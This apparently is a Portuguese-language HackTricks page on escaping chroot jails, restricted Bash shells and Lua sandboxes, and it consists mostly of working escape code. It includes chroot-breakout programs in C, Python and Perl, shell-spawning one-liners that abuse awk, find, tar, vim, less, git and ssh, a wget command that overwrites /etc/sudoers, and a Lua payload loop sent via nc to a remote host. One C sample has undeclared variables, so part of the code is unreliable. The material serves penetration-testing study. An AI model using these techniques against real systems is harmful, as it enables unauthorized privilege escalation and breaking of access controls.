# <span class="translation-source-anchor" id="escaping-de-jails"></span><span class="translation-source-anchor" id="escaping-from-jails"></span>Escapando de jaulas

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Pesquise em** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **se você consegue executar algum binário com a propriedade "Shell"**

## <span class="translation-source-anchor" id="chroot-escapes"></span>Escapes de chroot

Da [Wikipédia](https://en.wikipedia.org/wiki/Chroot#Limitations): O mecanismo chroot **não foi concebido para se defender** contra adulterações intencionais feitas por **usuários** (**root**) **privilegiados**. Na maioria dos sistemas, os contextos de chroot não se empilham corretamente, e programas em chroot **com privilégios suficientes podem executar um segundo chroot para escapar**.\
Geralmente, isso significa que, para escapar, você precisa ser root dentro do chroot.<sup>[[4]](#references)</sup>

> [!TIP]
> A **ferramenta** [**chw00t**](https://github.com/earthquake/chw00t) foi criada para explorar os seguintes cenários e escapar do `chroot`.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + diretório atual

> [!WARNING]
> Se você é **root** dentro de um chroot, **pode escapar** criando **outro chroot**. Isso ocorre porque dois chroots não podem coexistir (no Linux). Portanto, se você criar uma pasta e, em seguida, **criar um novo chroot** nessa nova pasta estando **fora dela**, você ficará **fora do novo chroot** e, portanto, estará no sistema de arquivos.
>
> Isso acontece porque, geralmente, o chroot NÃO altera o diretório de trabalho para o diretório indicado; assim, você pode criar um chroot e continuar fora dele.<sup>[[4]](#references)[[5]](#references)</sup>

Geralmente, você não encontrará o binário `chroot` dentro de uma jaula chroot, mas **poderá compilar, enviar e executar** um binário:

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + descritor de arquivo salvo

> [!WARNING]
> Este caso é semelhante ao anterior, mas aqui o **invasor armazena um descritor de arquivo do diretório atual** e, em seguida, **cria o chroot em uma nova pasta**. Por fim, como ele tem **acesso** a esse **FD** **fora** do chroot, acessa-o e **escapa**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + fork + UDS (soquetes de domínio Unix)

> [!WARNING]
> Os descritores de arquivo podem ser passados por soquetes de domínio Unix. Portanto:
>
> - Crie um processo filho (fork)
> - Crie um UDS para que o processo pai e o filho possam se comunicar
> - Executar chroot em um processo filho em uma pasta diferente
> - No processo pai, criar um descritor de arquivo de uma pasta que esteja fora do chroot do novo processo filho
> - Passar esse descritor de arquivo ao processo filho usando o UDS
> - O processo filho executa chdir nesse descritor de arquivo e, como ele está fora do chroot, escapará da prisão.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>Root + montagem

> [!WARNING]
>
> - Montar o dispositivo raiz (/) em um diretório dentro do chroot
> - Executar chroot nesse diretório
>
> Isso é possível no Linux.<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - Montar procfs em um diretório dentro do chroot (se ainda não estiver montado)
> - Procurar um PID que tenha uma entrada root/cwd diferente, como: /proc/1/root
> - Executar chroot nessa entrada.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### Root(?) + fork

> [!WARNING]
>
> - Criar um fork (processo filho), executar chroot em uma pasta diferente, mais profunda no sistema de arquivos, e fazer cd para ela
> - No processo pai, mover a pasta em que o processo filho está para uma pasta anterior ao chroot do filho
> - Esse processo filho se encontrará fora do chroot.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - A possibilidade de um processo se anexar com `ptrace` depende das credenciais, dos recursos e dos módulos de segurança habilitados, como o Yama; portanto, a depuração entre processos do mesmo usuário pode ser restringida pela política do sistema.<sup>[[8]](#references)</sup>
> - Se a anexação for permitida, você poderá usar ptrace em um processo e executar um shellcode dentro dele ([veja este exemplo](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Jails do Bash

### <span class="translation-source-anchor" id="enumeration"></span>Enumeração

Obter informações sobre a jail:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="modify-path"></span>Modificar PATH

Verificar se você pode modificar a variável de ambiente PATH.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="usando-vim"></span><span class="translation-source-anchor" id="using-vim"></span>Usando o vim

Se o Vim estiver disponível, defina a opção `shell` como um shell que você possa executar e invoque `:shell`.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-e-visualizadores-de-ajuda"></span><span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Paginadores e visualizadores de ajuda

Muitos ambientes restritos ainda deixam **paginadores** ou **visualizadores de ajuda** disponíveis. Geralmente é mais rápido abusar deles do que tentar reconstruir o `PATH`.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

Se `git` estiver disponível, sua opção `--paginate` envia a saída para `less` ou `$PAGER`, o que é útil quando há uma forma de escapar do paginador.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="one-liners-comuns-do-gtfobins"></span><span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Comandos de uma linha comuns do GTFOBins

Depois de descobrir quais binários estão acessíveis, teste primeiro os iniciadores de shell mais óbvios:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

Se você só puder **injetar argumentos** em um comando permitido (em vez de executá-lo livremente), consulte também o **GTFOArgs**.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="create-script"></span>Criar script

Verifique se você consegue criar um arquivo executável com _/bin/bash_ como conteúdo

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="obter-bash-via-ssh"></span><span class="translation-source-anchor" id="get-bash-from-ssh"></span>Obter o Bash via SSH

Se estiver acessando via SSH, muitas vezes você pode solicitar que o servidor execute um **programa diferente** em vez do shell de login restrito.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

Se `ssh` for um dos poucos binários permitidos localmente, lembre-se de que ele também pode ser explorado como um **GTFOBin**; as opções `LocalCommand` e `ProxyCommand` executam comandos auxiliares configurados localmente.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Declarar

No Bash, uma nameref redireciona as atribuições para outra variável, enquanto adicionar um elemento a `BASH_CMDS` inclui esse comando na tabela hash interna de comandos do Bash.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

A opção `-O` do Wget grava o conteúdo baixado no arquivo de saída especificado; se esse caminho permitir gravação, ela pode sobrescrever um arquivo como `/etc/sudoers`.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Wrappers de shell restrito (`git-shell`, `rssh`, `lshell`)

Alguns ambientes não iniciam um `rbash` simples, mas sim **wrappers** como `git-shell`, `rssh` ou `lshell`:

- `git-shell` aceita apenas comandos Git do lado do servidor, além de tudo o que estiver em `~/git-shell-commands/`. Se esse diretório existir, execute `help` para listar as ações personalizadas permitidas. Se você puder **gravar** nele, qualquer executável colocado nesse diretório ficará acessível.<sup>[[3]](#references)</sup>
- `rssh` / `lshell` geralmente permitem apenas operações com `scp`, `sftp`, `rsync` ou no estilo do Git. Nesses casos, priorize **mecanismos de gravação de arquivos** : envie `authorized_keys`, um arquivo de inicialização do shell ou um script auxiliar para um local gravável e, em seguida, reconecte-se com `ssh -t ...`.
- Se o wrapper apenas filtrar a linha de comando, liste os binários acessíveis e então volte a **GTFOBins / GTFOArgs**.

### <span class="translation-source-anchor" id="other-tricks"></span>Outros truques

Consulte também:

- [**Fireshell Security - Técnicas de escape de shells Linux restritas**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - Escapando de shells Linux restritas**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**A página a seguir também pode ser interessante:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Jails de Python

Dicas para escapar de jails de Python na página a seguir:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Jails de Lua

Nesta página, você encontra as funções globais às quais tem acesso dentro do Lua: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

As funções padrão `load`, `string.char` e `os.execute` podem montar e executar este trecho de código quando estão disponíveis.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

Uma função de tabela também pode ser obtida com `rawget`, em vez da sintaxe com ponto.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Use `pairs` para enumerar uma tabela de biblioteca.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

A ordem em que `pairs` enumera os índices da tabela não é especificada; portanto, não dependa de uma função específica aparecer primeiro. Se precisar executar uma função específica, você pode realizar um ataque de força bruta carregando diferentes ambientes Lua e chamando a primeira função da biblioteca.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Obter um shell interativo do Lua**: se você estiver em um shell Lua limitado, poderá obter um novo shell Lua (e, com sorte, ilimitado) chamando `debug.debug()`, que entra em um modo interativo.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Chw00t: como escapar de várias soluções de chroot (Bucsay Balazs, palestra e slides da DeepSec)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [Manual de referência do GNU Bash – O shell restrito](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – página do manual do Linux](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – ferramenta para escapar do chroot](https://github.com/earthquake/chw00t)
- [6] [unix(7) – página do manual do Linux](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – página do manual do Linux](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – página do manual do Linux](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – documentação do Vim](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Comandos internos do Bash – Manual de referência do GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Variáveis do Bash – Manual de referência do GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [Manual do GNU Wget](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – página de manual do OpenBSD](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – página de manual do OpenBSD](https://man.openbsd.org/ssh_config)
- [16] [Manual de referência do Lua 5.4](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: Lista de vetores de exploração de injeção de argumentos](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
